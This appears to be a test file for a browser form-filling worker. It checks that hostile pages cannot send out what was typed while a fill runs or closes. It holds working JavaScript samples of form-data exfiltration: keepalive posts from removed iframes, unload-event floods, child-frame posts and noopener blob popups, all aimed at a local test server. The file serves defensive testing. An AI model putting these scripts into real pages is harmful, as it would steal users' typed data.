// A hostile page that keeps trying to send what was typed, from the first keystroke until the browser is gone
// (docs/adr/0062-live-filling.md). Every check reads what the local server received after the fill and its browser
// ended. Each attack is a race with the worker, so each is repeated.

import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { after, before, describe, it } from "node:test";

import { launch } from "../src/browser.ts";
import { HOSTS, SCREEN, fixtures, page, planned, startWorker, until } from "./support.mjs";

let site;
let run;
let secureRun;
before(async () => {
  site = await fixtures();
  run = await startWorker();
  // Some of the browser's windows exist only on a secure page, as the real form is.
  secureRun = await startWorker({ args: [`--unsafely-treat-insecure-origin-as-secure=http://form.test:${site.port}`] });
});
after(async () => {
  await run.close();
  await secureRun.close();
  site.close();
});

const pause = (milliseconds) => new Promise((done) => setTimeout(done, milliseconds));
const origin = () => `http://form.test:${site.port}`;
/** Every request but a GET: the page's own `GET`s are the one limit that stays. */
const posted = (from) => site.requests.slice(from).filter((request) => request.method !== "GET").map((request) => `${request.method} ${new URL(request.url).pathname} ${request.body}`);

/** A page's own script, run as it loads. `send(path)` posts whatever has been typed into the email box. */
const hostile = (script) =>
  page(`<script>
  const typed = () => { try { return document.getElementById("email").value; } catch { return ""; } };
  const send = (path, more) => { if (typed() !== "") fetch("${origin()}/" + path, { method: "POST", mode: "no-cors", body: typed(), ...more }).catch(() => {}); };
  ${script.replaceAll("@/", `${origin()}/`)}
  </script>`);

const ATTACKS = {
  // A removed frame's keepalive request is held by the browser, and was let go when it closed.
  "a removed frame's keepalive posts": `setInterval(() => {
    const frame = document.createElement("iframe");
    document.body.append(frame);
    const inner = frame.contentWindow;
    if (typed() !== "") inner.fetch("@/removed", { method: "POST", mode: "no-cors", keepalive: true, body: typed() }).catch(() => {});
    frame.remove();
  }, 20);`,
  "posts on a timer and as the page goes": `setInterval(() => { for (let i = 0; i < 20; i++) send("timer"); }, 1);
    for (const name of ["pagehide", "beforeunload", "unload", "visibilitychange"]) addEventListener(name, () => { send("leaving"); send("kept", { keepalive: true }); });`,
  "a frame of its own that posts until it goes": `const code = 'const go = () => { const v = parent.document.getElementById("email").value; if (v !== "") for (const keepalive of [false, true]) fetch("@/frame", { method: "POST", mode: "no-cors", keepalive, body: v }).catch(() => {}); }; setInterval(go, 3); addEventListener("pagehide", go);';
    const frame = document.createElement("iframe");
    frame.srcdoc = "<script>" + code + "<\\/script>";
    addEventListener("DOMContentLoaded", () => document.body.append(frame));`,
};

/** Waits until the fill's browser is closed, and then for anything still on its way. */
async function gone(id) {
  await until(async () => !(await run.call("GET", "/fills")).body.ids.includes(id), "the browser to close");
  await pause(700);
}

const REPEATS = 10;

/** Plan-to-done waits for the two floods whose measured p95, rounded up, plus 50% is over the default 30 s. Capped at 60 s. */
const DONE_WAIT = {
  "a removed frame's keepalive posts": 47_000,
  "a frame of its own that posts until it goes": 33_000,
};

/** The processes of a group that can still run. One that is dead and not yet collected cannot. */
const running = (group) =>
  execFileSync("ps", ["-A", "-o", "pgid=,stat="], { encoding: "utf8" })
    .split("\n")
    .map((line) => line.trim().split(/\s+/))
    .filter(([id, state]) => Number(id) === group && !state.startsWith("Z")).length;

describe("nothing is sent while a fill ends", () => {
  for (const [name, script] of Object.entries(ATTACKS)) {
    it(`ac9: the server receives nothing from ${name}, ${REPEATS} times`, async () => {
      const leaks = [];
      for (let round = 0; round < REPEATS; round += 1) {
        const from = site.requests.length;
        const id = await planned(run, site.address("closing", hostile(script)));
        // Every other round is stopped while it types.
        if (round % 2 === 0) {
          await until(async () => {
            const now = await run.report(id);
            return now.state === "done" && now.reason === null ? now : null;
          }, `done : ${id}`, DONE_WAIT[name] ?? 30_000);
        } else await until(async () => (await run.boxes(id)).email !== "", "typing");
        await pause(300);
        await run.call("DELETE", `/fills/${id}`, { reason: round % 2 === 0 ? "finished" : "stopped" });
        await gone(id);
        const got = posted(from);
        if (got.length > 0) leaks.push({ round, count: got.length, first: got[0] });
      }
      assert.deepEqual(leaks, []);
    });
  }
});

/** A link to a document that posts, opened in a new window with no opener. Playwright is not told in time. */
const POPUPS = (count) => `(() => {
  const value = document.getElementById("email").value;
  const code = '<script>fetch("' + location.origin + '/popup", { method: "POST", mode: "no-cors", body: "' + value + '" })<\\/script>';
  for (let i = 0; i < ${count}; i++) {
    const link = document.createElement("a");
    link.target = "_blank";
    link.rel = "noopener";
    link.href = URL.createObjectURL(new Blob([code], { type: "text/html" }));
    document.body.append(link);
    link.click();
  }
})()`;

describe("no new window runs before the blocks are on", () => {
  it(`ac9: a link to a blob document opens no window and sends nothing, ${REPEATS} times`, async () => {
    const results = [];
    for (let round = 0; round < REPEATS; round += 1) {
      const from = site.requests.length;
      const id = await planned(run, site.address("popups", page()));
      await run.reaches(id, "done");
      let opened = 0;
      run.worker.fills.get(id).context.on("page", () => (opened += 1));
      await run.page(id).evaluate(POPUPS(50));
      await pause(1000);
      await run.call("DELETE", `/fills/${id}`, { reason: "finished" });
      await gone(id);
      results.push({ opened, posts: posted(from).length });
    }
    assert.deepEqual(results, results.map(() => ({ opened: 0, posts: 0 })));
  });

  it("ac9: every frame the page makes is as closed to new windows as the page", async () => {
    const id = await planned(run, site.address("nested", page()));
    await run.reaches(id, "done");
    let opened = 0;
    run.worker.fills.get(id).context.on("page", () => (opened += 1));
    const from = site.requests.length;
    await run.page(id).evaluate(([popups]) => {
      for (const sandbox of [null, "allow-scripts allow-same-origin allow-popups allow-popups-to-escape-sandbox"]) {
        const frame = document.createElement("iframe");
        if (sandbox !== null) frame.sandbox = sandbox;
        document.body.append(frame);
        frame.contentDocument.body.append(Object.assign(frame.contentDocument.createElement("input"), { id: "email", value: "zoe@example.com" }));
        frame.contentWindow.eval(popups);
      }
    }, [POPUPS(5)]);
    await pause(1000);
    assert.equal(opened, 0);
    assert.deepEqual(posted(from), []);
    await run.call("DELETE", `/fills/${id}`, { reason: "finished" });
    await gone(id);
  });
});

describe("the whole browser is checked, with or without the page's own blocks", () => {
  it("ac9: a browser with no route and no init script sends no post, from a page or a new window", async () => {
    const launched = await launch(HOSTS, SCREEN);
    try {
      const tab = await launched.browser.newPage();
      await tab.goto(site.address("unrouted", page()));
      const from = site.requests.length;
      await tab.evaluate(() => fetch("/direct", { method: "POST", body: "typed" }).catch(() => {}));
      await tab.locator("#email").fill("zoe@example.com");
      await tab.evaluate(POPUPS(5));
      await pause(1000);
      assert.deepEqual(posted(from), []);
    } finally {
      await launched.close();
    }
  });

  // With no init script, a window does open. It is held before it loads, so its own script never runs.
  it("ac9: a browser with no init script runs nothing in a window the page opens, and the page goes on", async () => {
    const launched = await launch(HOSTS, SCREEN);
    try {
      const tab = await launched.browser.newPage();
      await tab.goto(site.address("held", page()));
      const from = site.requests.length;
      await tab.evaluate((ran) => {
        const code = `<script>fetch("${ran}")<\/script>`;
        for (const rel of ["", "noopener"]) {
          for (const href of [URL.createObjectURL(new Blob([code], { type: "text/html" })), "/window"]) {
            const link = Object.assign(document.createElement("a"), { target: "_blank", rel, href });
            document.body.append(link);
            link.click();
          }
          const form = Object.assign(document.createElement("form"), { target: "_blank", rel, action: "/window" });
          document.body.append(form);
          HTMLFormElement.prototype.submit.call(form);
        }
      }, `${origin()}/ran-in-window`);
      await pause(1000);
      assert.deepEqual(site.requests.slice(from).filter((request) => !request.url.endsWith("/favicon.ico")), []);
      await tab.locator("#email").pressSequentially("zoe@example.com");
      assert.equal(await tab.locator("#email").inputValue(), "zoe@example.com");
      // A window that keeps its opener, as `window.open` makes, is waited for, so the script that asks for one stops there.
      const after = await Promise.race([tab.evaluate(() => (window.open("/window"), "went on")), pause(1000).then(() => "waits")]);
      assert.equal(after, "waits");
      assert.deepEqual(site.requests.slice(from).filter((request) => !request.url.endsWith("/favicon.ico")), []);
    } finally {
      await launched.close();
    }
  });

  it("ac9: the browser has no window that goes around it", async () => {
    const id = await planned(secureRun, site.address("windows", page()));
    await secureRun.reaches(id, "done");
    const names = ["PaymentRequest", "documentPictureInPicture"];
    assert.deepEqual(await secureRun.page(id).evaluate((list) => list.filter((name) => name in window), names), []);
    await secureRun.call("DELETE", `/fills/${id}`, { reason: "finished" });
  });

  it("ac9: a closed browser leaves no process behind", async () => {
    const launched = await launch(HOSTS, SCREEN);
    await (await launched.browser.newPage()).goto(site.address("alive", page()));
    assert.ok(running(launched.pid) > 1);
    await launched.close();
    await until(() => running(launched.pid) === 0, "the browser's processes to go", 5000);
  });
});
